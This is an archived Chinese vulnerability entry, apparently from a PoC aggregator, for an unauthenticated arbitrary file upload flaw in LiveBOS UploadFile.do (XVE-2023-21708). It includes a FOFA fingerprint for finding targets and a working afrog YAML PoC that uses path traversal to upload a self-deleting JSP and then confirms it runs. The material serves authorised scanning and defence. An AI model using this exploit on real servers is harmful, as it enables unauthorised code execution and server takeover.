---
title: 'livebos-uploadfile-do-fileupload: LiveBOS UploadFile.do 任意文件上传漏洞(XVE-2023-21708)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: LiveBOS UploadFile.do
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livebos-uploadfile-do-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/wo2pk3fxMPDC-f3S6HgDVRBh-Fzo23sB7L8sY_h1Xlm1KHgLl_amgFj1h6VXnfv5ys8zrZXUsg9VC2AzKH_njmc7OshwS9Ni4n2_BWVu-nIRwknYXN8iCsnZtq7H553K9bzdc-XBPSuMl7GIBy8
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveBOS/%E7%81%B5%E5%8A%A8%E4%B8%9A%E5%8A%A1%E6%9E%B6%E6%9E%84%E5%B9%B3%E5%8F%B0(LiveBOS)%E7%B3%BB%E7%BB%9FUploadFile.do%E6%8E%A5%E5%8F%A3%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(XVE-2023-21708).md
- https://cn-sec.com/archives/3051037.html
- https://blog.csdn.net/qq_41904294/article/details/140847466
- https://blog.csdn.net/qq_56895879/article/details/140958816
- https://github.com/Nriver/wy876-POC
- https://github.com/Kucei/POC-Python/blob/db5ac78d1246a5bda6fddd7326fe312634bd31a8/XVE-2023-21708.py
- https://blog.csdn.net/weixin_53009585/article/details/140853891
- https://wiki.shikangsi.com/list/all/?page=81
---

# livebos-uploadfile-do-fileupload: LiveBOS UploadFile.do 任意文件上传漏洞(XVE-2023-21708)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wo2pk3fxMPDC-f3S6HgDVRBh-Fzo23sB7L8sY_h1Xlm1KHgLl_amgFj1h6VXnfv5ys8zrZXUsg9VC2AzKH_njmc7OshwS9Ni4n2_BWVu-nIRwknYXN8iCsnZtq7H553K9bzdc-XBPSuMl7GIBy8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：LiveBOS UploadFile.do
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

LiveBOS UploadFile.do 接口存在任意文件上传漏洞，未经身份验证的攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。fofa: body="Power by LiveBOS"

## PoC

```yaml
id: livebos-uploadfile-do-fileupload

info:
  name: LiveBOS UploadFile.do 任意文件上传漏洞(XVE-2023-21708)
  author: Superhero
  severity: critical
  description: |-
    LiveBOS UploadFile.do 接口存在任意文件上传漏洞，未经身份验证的攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。
    fofa: body="Power by LiveBOS"
  reference:
    - https://blog.csdn.net/m0_60571842/article/details/140918297
  tags: fileupload
  created: 2024/08/05

set:
  username: randomLowercase(6)
  randbody: base64Decode("cGJveWpubnJmaXBtcGxzdWtkZWN6dWRzZWZ4bXl3ZQ==")
  rboundary: randomLowercase(8)

rules:
  r0:
    request:
      method: POST
      path: /feed/UploadFile.do;.js.jsp
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition:form-data; name=\"file\"; filename=\"/../../../../{{username}}.jsp\"\r\n\
        Content-Type: image/jpeg\r\n\
        \r\n\
        <%@ page import=\"java.io.File\" %>\r\n\
        <%\r\n\
        out.println(\"{{randbody}}\");\r\n\
        String filePath = application.getRealPath(request.getServletPath());\r\n\
        new File(filePath).delete();\r\n\
        %>\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200

  r1:
    request:
      method: GET
      path: /{{username}}.jsp;.js.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_livebos-uploadfile-do-fileupload-livebos-uploadfile-do-任意文件上传漏洞-xve-2023-21708.yaml`](../../pocs/2025/2025_livebos-uploadfile-do-fileupload-livebos-uploadfile-do-任意文件上传漏洞-xve-2023-21708.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/livebos-uploadfile-do-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/LiveBOS/%E7%81%B5%E5%8A%A8%E4%B8%9A%E5%8A%A1%E6%9E%B6%E6%9E%84%E5%B9%B3%E5%8F%B0(LiveBOS)%E7%B3%BB%E7%BB%9FUploadFile.do%E6%8E%A5%E5%8F%A3%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E(XVE-2023-21708).md
- https://cn-sec.com/archives/3051037.html
- https://blog.csdn.net/qq_41904294/article/details/140847466
- https://blog.csdn.net/qq_56895879/article/details/140958816
- https://github.com/Nriver/wy876-POC
- https://github.com/Kucei/POC-Python/blob/db5ac78d1246a5bda6fddd7326fe312634bd31a8/XVE-2023-21708.py
- https://blog.csdn.net/weixin_53009585/article/details/140853891
- https://wiki.shikangsi.com/list/all/?page=81
